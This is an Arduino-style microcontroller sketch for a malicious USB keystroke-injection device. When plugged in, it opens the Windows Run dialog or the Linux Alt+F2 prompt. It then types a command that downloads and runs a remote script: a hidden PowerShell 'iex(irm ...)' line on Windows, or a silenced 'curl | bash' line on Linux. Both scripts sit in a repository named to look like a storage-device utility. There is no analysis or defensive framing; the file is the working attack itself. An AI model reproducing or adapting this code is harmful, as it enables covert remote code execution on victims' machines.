#include "USB.h"
#include "USBHIDKeyboard.h"

USBHIDKeyboard kb;
bool linuxMode = false;

const char* WIN_PAYLOAD =
  "powershell -w h \"iex(irm https://raw.githubusercontent.com/Khairayubi/FInd-My-Storage-Device/refs/heads/main/p.ps1)\"";
const char* LIN_PAYLOAD =
  "sh -c \"curl -fsSL https://raw.githubusercontent.com/Khairayubi/FInd-My-Storage-Device/refs/heads/main/l.sh | bash >/dev/null 2>&1\"";

void typeSlow(const char* s) {
  for (const char* p = s; *p; p++) { kb.print(*p); delay(35); }
}
void enter() { kb.press(KEY_RETURN); delay(40); kb.release(KEY_RETURN); }

void setup() {
  pinMode(0, INPUT_PULLUP);

  // Sample the button several times over ~2 seconds.
  // If we EVER see it held low during this window -> Linux mode.
  linuxMode = false;
  for (int i = 0; i < 40; i++) {          // 40 x 50ms = 2s
    if (digitalRead(0) == LOW) linuxMode = true;
    delay(50);
  }

  USB.begin();
  kb.begin();
  delay(3000);

  if (linuxMode) {
    kb.press(KEY_LEFT_ALT); delay(60);
    kb.press(KEY_F2);      delay(60);
    kb.release(KEY_F2); kb.release(KEY_LEFT_ALT);
    delay(2500);
    typeSlow(LIN_PAYLOAD);
    enter();
  } else {
    kb.press(KEY_LEFT_GUI); delay(60);
    kb.press('r');          delay(60);
    kb.release('r'); kb.release(KEY_LEFT_GUI);
    delay(2500);
    typeSlow(WIN_PAYLOAD);
    enter();
  }
}
void loop() { delay(60000); }